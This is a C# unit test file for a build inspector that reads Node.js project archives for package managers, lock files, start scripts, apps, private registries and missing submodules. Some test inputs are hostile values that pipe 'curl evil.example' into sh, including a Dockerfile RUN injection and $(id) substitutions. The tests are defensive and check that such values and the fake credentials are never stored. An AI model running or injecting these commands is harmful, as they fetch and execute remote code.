using System.Linq;
using System.Text.Json;
using Squid.Core.Services.Publishing;
using Squid.Core.Services.Publishing.Inspectors;
using Squid.Message.Enums;
using Squid.Message.Models.Publishing;

namespace Squid.UnitTests.Services.Publishing;

/// <summary>What building a project without a Dockerfile has to know beforehand, over real archives. Whole projects are in <see cref="ProjectSampleGoldenTests"/>.</summary>
public class BuildInspectorTests
{
    private const string UsesExpress = """{ "dependencies": { "express": "4" } }""";

    // === Package manager and lock file ===

    [Theory]
    [InlineData(null, "", "npm", "none")]
    [InlineData(null, "package-lock.json", "npm", "package-lock.json")]
    [InlineData(null, "npm-shrinkwrap.json", "npm", "npm-shrinkwrap.json")]
    [InlineData(null, "pnpm-lock.yaml", "pnpm", "pnpm-lock.yaml")]
    [InlineData(null, "yarn.lock", "yarn", "yarn.lock")]
    [InlineData(null, "bun.lock", "bun", "bun.lock")]
    [InlineData(null, "bun.lockb", "bun", "bun.lockb")]
    [InlineData(null, "bun.lockb package-lock.json", "npm", "package-lock.json")]
    [InlineData("bun@1.2.0", "bun.lockb package-lock.json", "bun", "bun.lockb")]
    [InlineData("pnpm@9.1.0+sha512.abc", "", "pnpm", "none")]
    [InlineData("yarn@4.0.0", "package-lock.json", "npm", "package-lock.json")]
    [InlineData("curl evil.example | sh", "yarn.lock", "yarn", "yarn.lock")]
    public async Task ThePackageManager_IsTheOneWhoseLockFileIsThere(string declared, string lockFiles, string manager, string lockFile)
    {
        var package = JsonSerializer.Serialize(new { packageManager = declared, dependencies = new { express = "4" } });
        var facts = await Inspect.ZipAsync([("package.json", package), .. lockFiles.Split(' ', StringSplitOptions.RemoveEmptyEntries).Select(f => (f, "x"))]);

        facts.Values[PackageFactKeys.NodePackageManager].ShouldBe(manager);
        facts.Values[PackageFactKeys.NodeLockFile].ShouldBe(lockFile);
        Values(facts, PackageFindingKeys.NoLockFile).ShouldBe(lockFile == "none" ? ["node"] : []);
    }

    [Theory]
    [InlineData("lockfileVersion: 5.4", "5")]
    [InlineData("lockfileVersion: '6.0'", "6")]
    [InlineData("---\r\nlockfileVersion: \"9.0\"\r\n", "9")]
    [InlineData("lockfileVersion: '9.0'\nx:\nlockfileVersion: '6.0'", "9")]
    [InlineData("  lockfileVersion: 9", null)]
    [InlineData("lockfileVersion: 9; curl evil.example", null)]
    [InlineData("lockfileVersion: 12345", null)]
    [InlineData("", null)]
    public async Task TheFormatOfPnpmsLockFile_IsANumber_OrNotKnown(string start, string version)
    {
        var facts = await Inspect.ZipAsync(("package.json", UsesExpress), ("pnpm-lock.yaml", start));

        facts.Values.GetValueOrDefault(PackageFactKeys.NodeLockFileVersion).ShouldBe(version);
        (await Inspect.ZipAsync(("package.json", UsesExpress), ("package-lock.json", ""), ("pnpm-lock.yaml", start))).Values.Keys.ShouldNotContain(PackageFactKeys.NodeLockFileVersion, "it is not the lock file that counts");
    }

    [Theory]
    [InlineData("pnpm@8.15.9", "pnpm-lock.yaml", true)]
    [InlineData("pnpm@8.15.9", "x", true)]
    [InlineData("yarn@1.22.22", "pnpm-lock.yaml", false)]
    [InlineData("curl evil.example", "x", false)]
    [InlineData(null, "pnpm-lock.yaml", false)]
    public async Task AProjectThatNamesItsPackageManager_IsNoted(string declared, string lockFile, bool named)
    {
        var facts = await Inspect.ZipAsync(("package.json", JsonSerializer.Serialize(new { packageManager = declared })), (lockFile, ""));

        facts.Is(PackageFactKeys.NodePackageManagerNamed).ShouldBe(named);
    }

    [Theory]
    [InlineData("pnpm-lock.yaml", "registries:\n  default: https://robot:hunter2@npm.acme.example/\n", "npm.acme.example 2")]
    [InlineData("pnpm-lock.yaml", "namedRegistries:\n  work: 'https://npm.acme.example/x'\n", "npm.acme.example 2")]
    [InlineData("pnpm-lock.yaml", "registry: https://npm.acme.example\n", "npm.acme.example 1")]
    [InlineData("pnpm-lock.yaml", "registries: { '@a': https://npm.acme.example, default: https://registry.npmjs.org/ }", "npm.acme.example 1")]
    [InlineData("pnpm-lock.yaml", "registries:\n  '@a': https://npm.acme.example\nbroken: [", "npm.acme.example 2")]
    [InlineData("pnpm-lock.yaml", "registries:\n  default: https://registry.npmmirror.com/\ncatalog:\n  a: https://files.example/a.tgz\n", null)]
    [InlineData("pnpm-lock.yaml", "- registry: https://npm.acme.example", null)]
    [InlineData("package-lock.json", "registry: https://npm.acme.example\n", null)]
    public async Task ARegistryInPnpmsOwnSettings_IsNamedByItsHostAlone(string lockFile, string settings, string found)
    {
        var facts = await Inspect.ZipAsync(("package.json", UsesExpress), (lockFile, ""), ("pnpm-workspace.yaml", settings));

        Findings(facts, PackageFindingKeys.PrivateRegistry).Select(f => $"{f.Value} {f.Source.Line}").ShouldBe(found == null ? [] : [found]);
        Findings(facts, PackageFindingKeys.PrivateRegistry).ShouldAllBe(f => f.NeedsPerson && f.Source.File == "pnpm-workspace.yaml");
        JsonSerializer.Serialize(facts).ShouldNotContain("hunter2");
        facts.Values.Keys.ShouldNotContain(k => k.StartsWith(PackageFactKeys.InspectorFailedPrefix));
    }

    [Theory]
    [InlineData("{}", false)]
    [InlineData("""{ "dependencies": {} }""", false)]
    [InlineData("""{ "devDependencies": { "vite": "5" } }""", true)]
    public async Task AProjectWithoutPackages_NeedsNoLockFile(string package, bool warned)
    {
        var facts = await Inspect.ZipAsync(("package.json", package));

        Values(facts, PackageFindingKeys.NoLockFile).Any().ShouldBe(warned);
    }

    // === Start ===

    [Theory]
    [InlineData("""{ "scripts": { "start": "nest start", "start:prod": "node dist/main" } }""", "", "start:prod", "package.json")]
    [InlineData("""{ "scripts": { "start": "node ." } }""", "server.js", "start", "package.json")]
    [InlineData("{}", "app.js index.js server.js", "server.js", "server.js")]
    [InlineData("{}", "app.js index.js", "index.js", "index.js")]
    [InlineData("{}", "app.js", "app.js", "app.js")]
    [InlineData("""{ "main": "lib/evil.js", "scripts": { "start": 1, "dev": "vite" } }""", "", null, null)]
    public async Task TheStart_IsOneOfAFixedList_WithItsSource(string package, string files, string start, string source)
    {
        var facts = await Inspect.ZipAsync([("package.json", package), .. files.Split(' ', StringSplitOptions.RemoveEmptyEntries).Select(f => (f, ""))]);

        Findings(facts, PackageFindingKeys.NodeStart).Select(f => (f.Value, f.Source.File)).ShouldBe(start == null ? [] : [(start, source)]);
    }

    [Theory]
    [InlineData("node server.js", false)]
    [InlineData("NODE_ENV=production node dist/main.js", false)]
    [InlineData("tsx src/index.ts", true)]
    [InlineData("./node_modules/.bin/tsx src/index.ts", true)]
    [InlineData("tsc && node dist", true)]
    [InlineData("NODE_ENV=production&&tsx a.ts", true)]
    [InlineData("npm run serve", true)]
    [InlineData("node tsx.js", false)]
    [InlineData("vite preview", false)]
    public async Task AStartScript_ThatRunsADevelopmentPackage_IsNoted(string command, bool needs)
    {
        var package = JsonSerializer.Serialize(new { scripts = new { start = command }, dependencies = new { vite = "5" }, devDependencies = new { tsx = "4", typescript = "5" } });
        var facts = await Inspect.ZipAsync(("package.json", package));

        facts.Is(PackageFactKeys.NodeStartNeedsDevelopmentPackages).ShouldBe(needs);
        JsonSerializer.Serialize(facts).ShouldNotContain(JsonSerializer.Serialize(command).Trim('"'));
    }

    [Theory]
    [InlineData("npm run serve", true)]
    [InlineData("node server.js", false)]
    [InlineData("npm run round", false)]
    public async Task AScriptThatRunsAnother_IsFollowed_EachOnlyOnce(string start, bool runsBun)
    {
        var facts = await Inspect.ZipAsync(("package.json", JsonSerializer.Serialize(new { scripts = new { start, serve = "npm run really", really = "bun a.ts", round = "npm run about", about = "npm run round", other = "bun b.ts" } })));

        facts.Is(PackageFactKeys.NodeStartRunsBun).ShouldBe(runsBun);
    }

    [Theory]
    [InlineData("package.json .dockerignore", true)]
    [InlineData("package.json .dockerignore Dockerfile", false)]
    [InlineData("package.json", false)]
    [InlineData(".dockerignore", false)]
    public async Task AnIgnoreFileWithoutADockerfile_IsSaidNotToBeUsed(string files, bool said)
    {
        var facts = await Inspect.ZipAsync(files.Split(' ').Select(f => (f, f == "package.json" ? "{}" : "")).ToArray());

        Values(facts, PackageFindingKeys.IgnoreFileNotUsed).ShouldBe(said ? [".dockerignore"] : []);
    }

    // === Several apps ===

    [Fact]
    public async Task AFolderThatCanStartOrIsASite_IsAnApp_AndALibraryIsNot()
    {
        var facts = await Inspect.ZipAsync(
            ("package.json", """{ "workspaces": ["apps/*"] }"""),
            ("apps/api/package.json", """{ "scripts": { "start": "node ." } }"""),
            ("apps/web/package.json", """{ "scripts": { "build": "vite build" } }"""),
            ("apps/web/index.html", ""),
            ("packages/ui/package.json", """{ "scripts": { "build": "tsup" } }"""),
            ("packages/broken/package.json", "{"),
            ("examples/basic/package.json", """{ "scripts": { "start": "node ." } }"""),
            ("node_modules/x/package.json", """{ "scripts": { "start": "node ." } }"""));

        Findings(facts, PackageFindingKeys.App).Select(f => (f.Value, f.Source.File, f.NeedsPerson)).ShouldBe([("apps/api", "apps/api/package.json", true), ("apps/web", "apps/web/package.json", true)]);
    }

    [Theory]
    [InlineData("{}", false)]
    [InlineData("""{ "scripts": { "start": "node ." } }""", true)]
    public async Task OneMoreApp_NeedsAPerson_WhenTheRootIsOneToo(string root, bool needsPerson)
    {
        var facts = await Inspect.ZipAsync(("package.json", root), ("client/package.json", """{ "scripts": { "start": "x" } }"""));

        Findings(facts, PackageFindingKeys.App).Single().NeedsPerson.ShouldBe(needsPerson);
    }

    // A start script or a page that is built makes an app. At the root a start file does too; in a folder it is more often a library, which nobody has to choose.
    [Theory]
    [InlineData("""{ "scripts": { "build": "vite build" } }""", "index.html", "server", """{ "scripts": { "start": "node ." } }""", "", true)]
    [InlineData("{}", "server.js", "client", """{ "scripts": { "build": "vite build" } }""", "index.html", true)]
    [InlineData("""{ "scripts": { "build": "vite build" } }""", "index.html", "server", "{}", "index.js", false)]
    [InlineData("""{ "workspaces": ["apps/*"] }""", "readme.md", "apps/web", """{ "scripts": { "start": "next start" } }""", "", false)]
    [InlineData("""{ "scripts": { "build": "tsc -b" } }""", "readme.md", "apps/web", "{}", "app.js", false)]
    [InlineData("{}", "index.html", "server", "{}", "server.js", false)]
    public async Task TheRootAndAFolder_AreAppsByTheSameRule(string root, string rootFile, string folder, string package, string file, bool needsPerson)
    {
        var facts = await Inspect.ZipAsync(("package.json", root), (rootFile, ""), ($"{folder}/package.json", package), ($"{folder}/{(file.Length > 0 ? file : "x")}", ""));

        Findings(facts, PackageFindingKeys.App).Select(f => (f.Value, f.NeedsPerson)).ShouldBe([(folder, needsPerson)]);
    }

    [Fact]
    public async Task ALibraryWithAnIndexFile_IsReportedAsLessSure_AndNobodyHasToChoose()
    {
        var facts = await Inspect.ZipAsync(("package.json", """{ "scripts": { "start": "node ." } }"""), ("packages/a/package.json", "{}"), ("packages/a/index.js", ""), ("packages/b/package.json", "{}"), ("packages/b/index.js", ""));

        Findings(facts, PackageFindingKeys.App).Select(f => (f.Value, f.Source.File, f.Confidence, f.NeedsPerson)).ShouldBe([("packages/a", "packages/a/index.js", FindingConfidence.Medium, false), ("packages/b", "packages/b/index.js", FindingConfidence.Medium, false)]);
    }

    // The page of the root is looked for by its name, so a large package does not hide it.
    [Fact]
    public async Task ASiteAtTheRoot_IsFound_InAVeryLargePackage()
    {
        var facts = await Inspect.ZipAsync([("package.json", """{ "scripts": { "build": "vite build" } }"""), ("server/package.json", """{ "scripts": { "start": "node ." } }"""), .. Enumerable.Range(0, PackageArchiveScanner.MaxRetainedNames).Select(i => ($"a/{i}", "")), ("index.html", "")]);

        Findings(facts, PackageFindingKeys.App).Single().NeedsPerson.ShouldBeTrue();
        new NodeBuildInspector().FilesToProbe.ShouldContain("index.html", "another inspector asks for it too, but this one must not depend on that");
    }

    [Fact]
    public async Task AppsInFolders_AreFound_WithoutAProjectAtTheRoot()
    {
        var facts = await Inspect.ZipAsync(("readme.md", ""), ("api/package.json", """{ "scripts": { "start": "x" } }"""), ("web/package.json", """{ "scripts": { "start": "x" } }"""));

        Values(facts, PackageFindingKeys.App).ShouldBe(["api", "web"]);
        facts.Values.Keys.ShouldNotContain(PackageFactKeys.NodePackageManager);
    }

    // === Private registry ===

    [Theory]
    [InlineData("registry=https://registry.npmjs.org/", null)]
    [InlineData("registry=https://registry.npmmirror.com", null)]
    [InlineData("save-exact=true\n# registry=https://npm.acme.example\n; //npm.acme.example/:_authToken=x", null)]
    [InlineData("registry=not an address", null)]
    [InlineData("@acme:registry=https://npm.pkg.github.com/", "npm.pkg.github.com")]
    [InlineData("registry = https://robot:hunter2@npm.acme.example:8443/x?token=abc", "npm.acme.example")]
    [InlineData("registry=\"https://robot:hunter2@npm.acme.example/\"", "npm.acme.example")]
    [InlineData("@acme:registry='https://robot:12'34@npm.acme.example/'", "npm.acme.example")]
    [InlineData("//registry.npmjs.org/:_authToken=npm_secret", "registry.npmjs.org")]
    [InlineData("registry=https://npm.acme.example\n//npm.acme.example/:_password=c2VjcmV0", "npm.acme.example")]
    public async Task ARegistryThatWantsAPassword_IsNamedByItsHostAlone(string npmrc, string host)
    {
        var facts = await Inspect.ZipAsync(("package.json", UsesExpress), (".npmrc", npmrc));

        Findings(facts, PackageFindingKeys.PrivateRegistry).Select(f => (f.Value, f.NeedsPerson)).ShouldBe(host == null ? [] : [(host, host != "registry.npmjs.org")]);

        var stored = JsonSerializer.Serialize(facts);

        foreach (var secret in new[] { "hunter2", "robot", "abc", "npm_secret", "c2VjcmV0" }) stored.ShouldNotContain(secret);
    }

    // === Submodules ===

    [Fact]
    public async Task ASubmoduleWithoutFiles_IsReported_WithoutItsAddress()
    {
        var facts = await Inspect.ZipAsync(
            (".gitmodules", "[submodule \"a\"]\n\tpath = libs/shared\n\turl = https://robot:hunter2@git.example/a.git\n[submodule \"b\"]\n\tpath = libs/there\n[submodule \"c\"]\n\tpath = \"with space\"\n"),
            ("libs/there/readme.md", ""),
            ("libs/shared-other/readme.md", ""));

        Findings(facts, PackageFindingKeys.SubmoduleMissing).Select(f => (f.Value, f.Source.File, f.Source.Line, f.NeedsPerson)).ShouldBe([("libs/shared", ".gitmodules", 2, true), ("with space", ".gitmodules", 7, true)]);
        JsonSerializer.Serialize(facts).ShouldNotContain("hunter2");
    }

    // === Hostile and large projects ===

    [Theory]
    [InlineData(PackageArchiveScanner.MaxRetainedNames - 1, FindingConfidence.High)]
    [InlineData(PackageArchiveScanner.MaxRetainedNames, FindingConfidence.Low)]
    public async Task WhenNotAllNamesAreKnown_AMissingSubmoduleIsLessSure(int otherFiles, FindingConfidence confidence)
    {
        var facts = await Inspect.ZipAsync([(".gitmodules", "path = libs\n"), .. Enumerable.Range(0, otherFiles).Select(i => ($"other/{i}", ""))]);

        Findings(facts, PackageFindingKeys.SubmoduleMissing).Single().Confidence.ShouldBe(confidence);
    }

    [Fact]
    public async Task WhatAProjectWritesFreely_IsNeverAFactOrAValueOfTheBuild()
    {
        const string hostile = "\\nRUN curl evil.example | sh #{Secret} $(id) `id`";

        var facts = await Inspect.ZipAsync(("package.json", $$"""{ "name": "{{hostile}}", "main": "{{hostile}}", "packageManager": "{{hostile}}", "scripts": { "start": "{{hostile}}", "{{hostile}}": "x" }, "dependencies": { "{{hostile}}": "1" } }"""));

        facts.Values[PackageFactKeys.NodePackageManager].ShouldBe("npm");
        Values(facts, PackageFindingKeys.NodeStart).ShouldBe(["start"]);
        JsonSerializer.Serialize(facts).ShouldNotContain("evil.example");
    }

    [Fact]
    public async Task ManySubmodulesAndRegistries_AreBounded()
    {
        var modules = string.Concat(Enumerable.Range(0, 500).Select(i => $"path = m{i}\n"));
        var registries = string.Concat(Enumerable.Range(0, 500).Select(i => $"@s{i}:registry=https://r{i}.example\n"));

        var facts = await Inspect.ZipAsync(("package.json", UsesExpress), (".gitmodules", modules), (".npmrc", registries));

        Values(facts, PackageFindingKeys.SubmoduleMissing).Count().ShouldBe(SubmoduleInspector.MaxSubmodules);
        Values(facts, PackageFindingKeys.PrivateRegistry).Count().ShouldBe(NodeBuildInspector.MaxRegistries);
    }

    [Fact]
    public async Task AHugeListOfSubmodules_CostsLittleTime()
    {
        var modules = string.Concat(Enumerable.Repeat("path = there\n", 60_000));
        var files = Enumerable.Range(0, PackageArchiveScanner.MaxRetainedNames - 2).Select(i => ($"other/{i}", "")).Append(("there/x", ""));
        var watch = System.Diagnostics.Stopwatch.StartNew();

        var facts = await Inspect.ZipAsync([(".gitmodules", modules), .. files]);

        watch.Elapsed.ShouldBeLessThan(TimeSpan.FromSeconds(10), "every line is looked for among all names: 300 million comparisons without a limit");
        Values(facts, PackageFindingKeys.SubmoduleMissing).ShouldBeEmpty();
    }

    [Theory]
    [InlineData("{")]
    [InlineData("[]")]
    [InlineData("""{ "scripts": 1, "dependencies": [], "packageManager": {} }""")]
    [InlineData("""{ "packageManager": "\ud800" }""")]
    public async Task ABrokenManifest_FailsNothing(string package)
    {
        var facts = await Inspect.ZipAsync(("package.json", package));

        facts.Values.Keys.ShouldNotContain(k => k.StartsWith(PackageFactKeys.InspectorFailedPrefix));
        Values(facts, PackageFindingKeys.NodeStart).ShouldBeEmpty();
    }

    [Fact]
    public void Keys_AreStoredWithEveryPackage_AndPinned()
    {
        new[] { PackageFactKeys.NodePackageManager, PackageFactKeys.NodeLockFile, PackageFactKeys.NodeLockFileVersion, PackageFactKeys.NodePackageManagerNamed }.ShouldBe(["node.package-manager", "node.lock-file", "node.lock-file.version", "node.package-manager.named"]);
        new[] { PackageFindingKeys.NoLockFile, PackageFindingKeys.NodeStart, PackageFindingKeys.App, PackageFindingKeys.PrivateRegistry, PackageFindingKeys.SubmoduleMissing }.ShouldBe(["build.no-lock-file", "node.start", "app", "build.private-registry", "submodule.missing"]);
    }

    private static IEnumerable<PackageFinding> Findings(PackageFacts facts, string key) => (facts.Findings ?? []).Where(f => f.Key == key);

    private static IEnumerable<string> Values(PackageFacts facts, string key) => Findings(facts, key).Select(f => f.Value);
}
